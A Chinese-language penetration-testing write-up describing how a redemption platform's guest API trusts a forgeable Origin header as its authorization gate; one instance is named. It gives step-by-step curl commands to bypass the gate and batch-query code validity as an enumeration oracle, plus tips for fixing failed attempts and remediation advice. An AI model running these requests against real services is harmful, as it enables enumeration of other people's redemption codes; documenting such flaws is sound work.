# Origin 请求头 = 服务端授权门（可任意伪造）

## 0. 适用指纹
- 多品牌代充/兑换平台：单 API 域 + 多个品牌前端域；guest 兑换族路由形如 `/api/b2b/v1/guest/{orders,cards/validate,prepaid/query-batch}`
- 未带正确头时统一返回同一条“请从兑换页面提交请求”的 403 信封（固定文案 + 固定字节数，便于做基线）

## 1. 前置
- 零账号 / 零 Cookie / 零 Token / 无 Turnstile
- 只需一个**可伪造的请求头**：`Origin: https://<目标自己的兑换页域名>`（本实例为 `https://chongzhi.my`；换目标时从对方兑换页/前端 bundle 的 `document.domain`/`location.origin` 取值，不要照抄）
- `curl -sk --noproxy '*'` 直连（该族站点走平台 mitm 代理常 TLS EOF/改写 = 假阴性）
- 串行 ≥2.6s、全部空体只读，不提交任何真实兑换码

## 2. 四步判据（缺一不可）

```bash
API='https://<api-host>'; O='https://<目标兑换页域>'; J='Content-Type: application/json'

# ① 基线：不带 Origin → 门禁文案 403
curl -sS -k --noproxy '*' -X POST "$API/api/b2b/v1/guest/orders" -H "$J" --data-binary '{}' -w '\n%{http_code} %{size_download}\n'
# 期望 403 / 70B {"code":403,"message":"请从兑换页面提交请求。","data":null}

# ② 反证“不是通配”：换任意 Origin 或 null，应逐字节同一响应
curl ... -H 'Origin: https://evil-probe.example' --data-binary '{}'
curl ... -H 'Origin: null' --data-binary '{}'
# 两者 md5 必须与①完全相同

# ③ 决定性：只加白名单 Origin → 403 消失，进入业务层
curl ... -H "Origin: $O" --data-binary '{}'
# orders：400/91B「提交标识不正确，请重新打开兑换页面。」
# cards/validate：404/94B「兑换凭证不存在或当前不可操作，请联系客服。」（空体未报参数缺失 = 已直查库）
```

```bash
# ④ 放大面：越门后批量查询逐码 status（只提交明显的假码）
curl -sS -k --noproxy '*' -X POST "$API/api/b2b/v1/guest/prepaid/query-batch" \
  -H "$J" -H "Origin: $O" \
  --data-binary '{"codes":["ZZZZ-ZZZZ-ZZZZ-ZZZZ","A1B2C3D4E5F60718"]}'
# 期望 200 {"code":200,"message":"操作成功","data":{"items":[{"index":0,"codeMasked":"****","status":"unavailable"},...]}}
# 单批上限 100（空体时服务端自述“请填写1至100个兑换码”）
```

## 3. 定性关键：区分“授权判据”与“CORS”
- 若 Origin 是 CORS 协商键，被放行的响应应带 `Access-Control-Allow-Origin`；本例三条 b2b 路由（含被放行那发）**全无** ACAO ⇒ 该头只被服务端当准入判据消费。
- 若门禁是全局中间件，`GET /api/b2b/v1/guest/status` 也应 403；实测四种 Origin（含 evil/null）全部 200/136B 同 md5 ⇒ **按路由挂载**，仅 guest 兑换族成员受影响。

## 4. 影响边界（如实定级）
- 成立：零凭据、零成本非预期使用“兑换凭证校验”与“批量兑换码查询”，可对任意候选码取二值/三值判定（存在/可用 vs 不存在/不可用），单批 100 枚 = 有效性枚举 oracle。
- 未成立：本轮未兑换、未核销、未取得任何余额或资金变动；`exchangeEnabled=false`。故定 medium（越权使用查询能力 + 凭证 oracle），不要写成“可核销他人兑换码”。
- 若后续在 `orders` 或 redeem 路径拿到成功兑换回执，才可升级。

## 5. 失败时的常见原因
1. 一切请求都 403 → 你写的 Origin 不是白名单值（末尾斜杠、大小写、`http` vs `https`、子域都可能导致不匹配）；从目标自己的兑换页 JS 里取真实值。
2. 带 `Origin: null` 却放行 → 说明实现变成了宽松匹配，本轮“精确单值”结论作废，重新做 ②。
3. 只有 `GET .../status` 成功、POST 全 403 → 你可能把门禁路由和公共路由搞混了；门禁只挂在 guest 兑换族。
4. 走代理/带浏览器插件 → 响应被改写或 Origin 被剥掉，全阴性。

## 6. 修复方向
- 服务端授权不得以 `Origin`（客户端可控）作判据；改为服务端签发的短时 nonce/一次性 ticket 绑定会话与服务端存储。
- 即便保留 Origin，也必须叠加 CSRF token/双提交 Cookie 与速率限制；批量查询接口按会话/设备维度限速并审计。